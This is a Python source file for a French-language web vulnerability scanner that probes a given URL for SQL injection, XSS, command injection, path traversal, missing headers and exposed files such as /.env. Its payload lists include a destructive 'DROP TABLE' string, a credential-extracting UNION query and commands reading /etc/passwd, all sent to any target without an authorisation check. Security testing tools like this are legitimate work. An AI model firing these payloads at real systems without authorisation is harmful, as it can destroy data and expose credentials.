#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
═══════════════════════════════════════════════════════════════════════════════
  WEBSCAN - Scanner de Vulnérabilités Web
═══════════════════════════════════════════════════════════════════════════════
  Détecte : SQL Injection, XSS, Command Injection, Path Traversal,
            Headers de sécurité manquants, Informations sensibles exposées
"""

import sys
import re
import json
import time
import urllib.parse
import urllib.request
import ssl
from urllib.error import HTTPError, URLError

# ═══════════════════════════════════════════════════════════════════════════════
# COULEURS ANSI
# ═══════════════════════════════════════════════════════════════════════════════
class C:
    RESET = '\033[0m'
    BOLD = '\033[1m'
    DIM = '\033[2m'
    UNDERLINE = '\033[4m'
    RED = '\033[31m'
    GREEN = '\033[32m'
    YELLOW = '\033[33m'
    BLUE = '\033[34m'
    MAGENTA = '\033[35m'
    CYAN = '\033[36m'
    WHITE = '\033[37m'
    BRIGHT_RED = '\033[91m'
    BRIGHT_GREEN = '\033[92m'
    BRIGHT_YELLOW = '\033[93m'
    BRIGHT_BLUE = '\033[94m'
    BRIGHT_MAGENTA = '\033[95m'
    BRIGHT_CYAN = '\033[96m'
    BG_RED = '\033[41m'
    BG_GREEN = '\033[42m'
    BG_YELLOW = '\033[43m'
    BG_BLUE = '\033[44m'

# ═══════════════════════════════════════════════════════════════════════════════
# BANNER
# ═══════════════════════════════════════════════════════════════════════════════
def banner():
    print(f"""
{C.BRIGHT_CYAN}{C.BOLD}
 ██╗    ██╗███████╗██████╗ ███████╗ ██████╗ █████╗ ███╗   ██╗
 ██║    ██║██╔════╝██╔══██╗██╔════╝██╔════╝██╔══██╗████╗  ██║
 ██║ █╗ ██║█████╗  ██████╔╝███████╗██║     ███████║██╔██╗ ██║
 ██║███╗██║██╔══╝  ██╔══██╗╚════██║██║     ██╔══██║██║╚██╗██║
 ╚███╔███╔╝███████╗██████╔╝███████║╚██████╗██║  ██║██║ ╚████║
  ╚══╝╚══╝ ╚══════╝╚═════╝ ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
{C.RESET}
         {C.BRIGHT_YELLOW}🔍 Scanner de Vulnérabilités Web v2.0{C.RESET}
         {C.DIM}Éducatif uniquement - Testez vos propres sites{C.RESET}
""")

# ═══════════════════════════════════════════════════════════════════════════════
# UTILITAIRES
# ═══════════════════════════════════════════════════════════════════════════════
def clear():
    print('\033[2J\033[H', end='')

def print_separator():
    print(f"{C.DIM}{'═' * 80}{C.RESET}")

def print_box(title, content, color=C.BRIGHT_CYAN):
    lines = content.split('\n')
    max_len = max(len(line) for line in lines) if lines else 0
    max_len = max(max_len, len(title)) + 4
    print(f"\n{color}┌{'─' * max_len}┐{C.RESET}")
    print(f"{color}│{C.BOLD} {title}{' ' * (max_len - len(title) - 1)}│{C.RESET}")
    print(f"{color}├{'─' * max_len}┤{C.RESET}")
    for line in lines:
        print(f"{color}│{C.RESET} {line}{' ' * (max_len - len(line) - 1)}{color}│{C.RESET}")
    print(f"{color}└{'─' * max_len}┘{C.RESET}")

def slow_print(text, delay=0.01):
    for char in text:
        print(char, end='', flush=True)
        time.sleep(delay)
    print()

def make_request(url, data=None, headers=None, timeout=10):
    """Effectue une requête HTTP/HTTPS"""
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    
    req_headers = {
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36'
    }
    if headers:
        req_headers.update(headers)
    
    try:
        req = urllib.request.Request(url, data=data, headers=req_headers, method='GET' if data is None else 'POST')
        with urllib.request.urlopen(req, context=ctx, timeout=timeout) as response:
            return {
                'status': response.status,
                'headers': dict(response.headers),
                'body': response.read().decode('utf-8', errors='ignore'),
                'url': response.url
            }
    except HTTPError as e:
        return {
            'status': e.code,
            'headers': dict(e.headers),
            'body': e.read().decode('utf-8', errors='ignore'),
            'url': url,
            'error': str(e)
        }
    except URLError as e:
        return {'error': str(e), 'url': url}
    except Exception as e:
        return {'error': str(e), 'url': url}

# ═══════════════════════════════════════════════════════════════════════════════
# PAYLOADS DE TEST
# ═══════════════════════════════════════════════════════════════════════════════
SQL_PAYLOADS = [
    ("1' OR '1'='1", "OR condition toujours vraie"),
    ("1' OR 1=1--", "OR 1=1 avec commentaire"),
    ("1' UNION SELECT null,null,null--", "UNION SELECT basique"),
    ("1' AND 1=1--", "AND 1=1 (blind)"),
    ("1' AND 1=2--", "AND 1=2 (blind)"),
    ("1'; DROP TABLE users;--", "DROP TABLE (destructif)"),
    ("1' OR '1'='1' UNION SELECT username,password,3 FROM users--", "UNION data extraction"),
]

XSS_PAYLOADS = [
    ("<script>alert('XSS')</script>", "Script basique"),
    ("<img src=x onerror=alert('XSS')>", "Image onerror"),
    ("javascript:alert('XSS')", "Protocol javascript"),
    ("<body onload=alert('XSS')>", "Body onload"),
    ("<svg onload=alert('XSS')>", "SVG onload"),
    ('" onfocus=alert("XSS") autofocus "', "Input autofocus"),
]

CMD_PAYLOADS = [
    ("; cat /etc/passwd", "Command injection basique"),
    ("| whoami", "Pipe command"),
    ("`id`", "Backticks"),
    ("$(uname -a)", "Command substitution"),
    ("; ls -la", "Directory listing"),
]

PATH_PAYLOADS = [
    ("../../../etc/passwd", "Path traversal Linux"),
    ("..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", "Path traversal Windows"),
    ("....//....//etc/passwd", "Double dot bypass"),
    ("%2e%2e%2f%2e%2e%2fetc/passwd", "URL encoded traversal"),
]

# ═══════════════════════════════════════════════════════════════════════════════
# DÉTECTION DE VULNÉRABILITÉS
# ═══════════════════════════════════════════════════════════════════════════════
class VulnScanner:
    def __init__(self, target_url):
        self.target = target_url.rstrip('/')
        self.findings = []
        self.base_response = None
        
    def add_finding(self, severity, vuln_type, detail, payload=None, evidence=None):
        self.findings.append({
            'severity': severity,
            'type': vuln_type,
            'detail': detail,
            'payload': payload,
            'evidence': evidence,
            'timestamp': time.strftime('%H:%M:%S')
        })
        
        color = {
            'CRITICAL': C.BRIGHT_RED,
            'HIGH': C.RED,
            'MEDIUM': C.BRIGHT_YELLOW,
            'LOW': C.YELLOW,
            'INFO': C.BRIGHT_BLUE
        }.get(severity, C.WHITE)
        
        print(f"\n  {color}[{severity}]{C.RESET} {C.BOLD}{vuln_type}{C.RESET}")
        print(f"  {C.DIM}└─ {detail}{C.RESET}")
        if payload:
            print(f"  {C.DIM}└─ Payload: {C.BRIGHT_MAGENTA}{payload}{C.RESET}")
        if evidence:
            print(f"  {C.DIM}└─ Evidence: {evidence[:100]}...{C.RESET}")
    
    def scan_headers(self):
        """Vérifie les headers de sécurité manquants"""
        print(f"\n{C.BRIGHT_CYAN}[1/6] Scan des Headers de Sécurité...{C.RESET}")
        print_separator()
        
        resp = make_request(self.target)
        if 'error' in resp:
            self.add_finding('CRITICAL', 'Connexion', f"Impossible de joindre {self.target}: {resp['error']}")
            return False
            
        self.base_response = resp
        headers = resp.get('headers', {})
        
        security_headers = {
            'X-Frame-Options': 'Protection contre le clickjacking',
            'X-Content-Type-Options': 'Protection MIME sniffing',
            'X-XSS-Protection': 'Protection XSS navigateur',
            'Content-Security-Policy': 'Contrôle des ressources chargées',
            'Strict-Transport-Security': 'Force HTTPS',
            'Referrer-Policy': 'Contrôle des informations referrer',
            'Permissions-Policy': 'Contrôle des API navigateur'
        }
        
        for header, description in security_headers.items():
            if header not in headers:
                self.add_finding('MEDIUM', f'Header manquant: {header}', description)
        
        if 'Server' in headers:
            self.add_finding('LOW', 'Information Disclosure', f"Server header révélé: {headers['Server']}")
        
        if 'X-Powered-By' in headers:
            self.add_finding('LOW', 'Information Disclosure', f"X-Powered-By révélé: {headers['X-Powered-By']}")
            
        return True
    
    def scan_sql_injection(self):
        """Teste l'injection SQL sur les paramètres URL"""
        print(f"\n{C.BRIGHT_CYAN}[2/6] Scan SQL Injection...{C.RESET}")
        print_separator()
        
        test_url = f"{self.target}/?id=1"
        base = make_request(test_url)
        
        for payload, description in SQL_PAYLOADS:
            test_url = f"{self.target}/?id={urllib.parse.quote(payload)}"
            resp = make_request(test_url)
            
            if 'error' in resp:
                continue
                
            body = resp.get('body', '')
            
            # Détection par erreur SQL
            sql_errors = [
                'mysql_fetch_array', 'ORA-', 'SQL Server', 'PostgreSQL',
                'sqlite_query', 'syntax error', 'unexpected', 'near',
                'MySQL', 'mysqli', 'PDOException', 'SQLSTATE'
            ]
            
            for error in sql_errors:
                if error.lower() in body.lower():
                    self.add_finding('CRITICAL', 'SQL Injection', 
                        f"Erreur SQL détectée: {description}",
                        payload, body[max(0, body.lower().find(error.lower())-50):body.lower().find(error.lower())+100])
                    break
            else:
                # Détection par différence de taille (blind)
                base_len = len(base.get('body', ''))
                resp_len = len(body)
                if abs(resp_len - base_len) > 100 and '1=1' in payload:
                    self.add_finding('HIGH', 'SQL Injection (Possible)', 
                        f"Différence de taille significative: {description}",
                        payload)
    
    def scan_xss(self):
        """Teste les vulnérabilités XSS réfléchies"""
        print(f"\n{C.BRIGHT_CYAN}[3/6] Scan XSS (Cross-Site Scripting)...{C.RESET}")
        print_separator()
        
        for payload, description in XSS_PAYLOADS:
            test_url = f"{self.target}/?q={urllib.parse.quote(payload)}"
            resp = make_request(test_url)
            
            if 'error' in resp:
                continue
                
            body = resp.get('body', '')
            
            # Si le payload est réfléchi sans encodage
            if payload in body:
                self.add_finding('HIGH', 'XSS Réfléchi', 
                    f"Payload réfléchi sans encodage: {description}",
                    payload)
            elif urllib.parse.quote(payload) in body:
                self.add_finding('MEDIUM', 'XSS Réfléchi (URL encoded)', 
                    f"Payload réfléchi mais URL encodé: {description}",
                    payload)
    
    def scan_command_injection(self):
        """Teste l'injection de commandes"""
        print(f"\n{C.BRIGHT_CYAN}[4/6] Scan Command Injection...{C.RESET}")
        print_separator()
        
        for payload, description in CMD_PAYLOADS:
            test_url = f"{self.target}/?host={urllib.parse.quote(payload)}"
            resp = make_request(test_url)
            
            if 'error' in resp:
                continue
                
            body = resp.get('body', '')
            
            # Signes d'exécution de commande
            cmd_signs = [
                'root:', '/bin/bash', 'uid=', 'gid=', 'Windows IP',
                'Directory of', 'total ', 'drwxr-xr-x'
            ]
            
            for sign in cmd_signs:
                if sign in body:
                    self.add_finding('CRITICAL', 'Command Injection', 
                        f"Exécution de commande détectée: {description}",
                        payload, body[max(0, body.find(sign)-50):body.find(sign)+100])
                    break
    
    def scan_path_traversal(self):
        """Teste le path traversal"""
        print(f"\n{C.BRIGHT_CYAN}[5/6] Scan Path Traversal...{C.RESET}")
        print_separator()
        
        for payload, description in PATH_PAYLOADS:
            test_url = f"{self.target}/?file={urllib.parse.quote(payload)}"
            resp = make_request(test_url)
            
            if 'error' in resp:
                continue
                
            body = resp.get('body', '')
            
            # Signes de lecture de fichier
            file_signs = [
                'root:x:', 'daemon:', '/bin/sh', '127.0.0.1',
                'localhost', 'windows', 'system32'
            ]
            
            for sign in file_signs:
                if sign in body:
                    self.add_finding('CRITICAL', 'Path Traversal', 
                        f"Lecture de fichier système: {description}",
                        payload, body[max(0, body.find(sign)-50):body.find(sign)+100])
                    break
    
    def scan_sensitive_files(self):
        """Scanne les fichiers sensibles communs"""
        print(f"\n{C.BRIGHT_CYAN}[6/6] Scan des Fichiers Sensibles...{C.RESET}")
        print_separator()
        
        sensitive_paths = [
            '/.env', '/.git/config', '/.htaccess', '/config.php',
            '/wp-config.php', '/admin/', '/phpmyadmin/', '/.svn/entries',
            '/robots.txt', '/sitemap.xml', '/api/', '/backup/',
            '/.DS_Store', '/.well-known/security.txt', '/crossdomain.xml'
        ]
        
        for path in sensitive_paths:
            test_url = f"{self.target}{path}"
            resp = make_request(test_url)
            
            if 'error' in resp:
                continue
                
            status = resp.get('status', 0)
            if status == 200:
                body = resp.get('body', '')
                if len(body) > 0:
                    self.add_finding('HIGH', 'Fichier sensible accessible', 
                        f"{path} accessible (status 200)",
                        None, body[:100])
            elif status == 403:
                self.add_finding('LOW', 'Fichier sensible protégé', 
                    f"{path} existe mais protégé (403)")
    
    def generate_report(self):
        """Génère le rapport final"""
        print(f"\n{C.BRIGHT_GREEN}{'═' * 80}{C.RESET}")
        print(f"{C.BRIGHT_GREEN}{C.BOLD}{'RAPPORT DE SCAN':^80}{C.RESET}")
        print(f"{C.BRIGHT_GREEN}{'═' * 80}{C.RESET}")
        print(f"\n{C.BRIGHT_CYAN}Cible:{C.RESET} {self.target}")
        print(f"{C.BRIGHT_CYAN}Date:{C.RESET} {time.strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"{C.BRIGHT_CYAN}Total findings:{C.RESET} {len(self.findings)}")
        
        severity_count = {'CRITICAL': 0, 'HIGH': 0, 'MEDIUM': 0, 'LOW': 0, 'INFO': 0}
        for f in self.findings:
            severity_count[f['severity']] = severity_count.get(f['severity'], 0) + 1
        
        print(f"\n{C.BRIGHT_RED}CRITICAL: {severity_count['CRITICAL']}{C.RESET}")
        print(f"{C.RED}HIGH: {severity_count['HIGH']}{C.RESET}")
        print(f"{C.BRIGHT_YELLOW}MEDIUM: {severity_count['MEDIUM']}{C.RESET}")
        print(f"{C.YELLOW}LOW: {severity_count['LOW']}{C.RESET}")
        print(f"{C.BRIGHT_BLUE}INFO: {severity_count['INFO']}{C.RESET}")
        
        if self.findings:
            print(f"\n{C.BRIGHT_RED}{C.BOLD}⚠️  VULNÉRABILITÉS DÉTECTÉES :{C.RESET}\n")
            for i, finding in enumerate(self.findings, 1):
                color = {
                    'CRITICAL': C.BRIGHT_RED,
                    'HIGH': C.RED,
                    'MEDIUM': C.BRIGHT_YELLOW,
                    'LOW': C.YELLOW,
                    'INFO': C.BRIGHT_BLUE
                }.get(finding['severity'], C.WHITE)
                
                print(f"  {color}[{finding['severity']}]{C.RESET} {finding['type']}")
                print(f"     {C.DIM}{finding['detail']}{C.RESET}")
                if finding['payload']:
                    print(f"     {C.BRIGHT_MAGENTA}Payload: {finding['payload']}{C.RESET}")
                print()
        else:
            print(f"\n{C.BRIGHT_GREEN}✅ Aucune vulnérabilité détectée !{C.RESET}")
        
        # Sauvegarde JSON
        report_file = f"webscan_report_{int(time.time())}.json"
        with open(report_file, 'w') as f:
            json.dump({
                'target': self.target,
                'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
                'findings': self.findings
            }, f, indent=2)
        print(f"{C.BRIGHT_CYAN}📄 Rapport sauvegardé: {report_file}{C.RESET}\n")

# ═══════════════════════════════════════════════════════════════════════════════
# MENU PRINCIPAL
# ═══════════════════════════════════════════════════════════════════════════════
def main():
    clear()
    banner()
    
    if len(sys.argv) > 1:
        target = sys.argv[1]
    else:
        print(f"{C.BRIGHT_YELLOW}Usage: python3 webscan.py <URL>{C.RESET}")
        print(f"{C.DIM}Exemple: python3 webscan.py https://monsite.com{C.RESET}\n")
        target = input(f"{C.BRIGHT_CYAN}🌐 Entrez l'URL du site à scanner: {C.RESET}").strip()
    
    if not target.startswith(('http://', 'https://')):
        target = 'http://' + target
    
    print(f"\n{C.BRIGHT_GREEN}🚀 Démarrage du scan de {target}{C.RESET}\n")
    time.sleep(1)
    
    scanner = VulnScanner(target)
    
    # Lancer tous les scans
    if scanner.scan_headers():
        scanner.scan_sql_injection()
        scanner.scan_xss()
        scanner.scan_command_injection()
        scanner.scan_path_traversal()
        scanner.scan_sensitive_files()
    
    # Rapport final
    scanner.generate_report()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{C.BRIGHT_RED}⚠️  Scan interrompu.{C.RESET}\n")
        sys.exit(0)
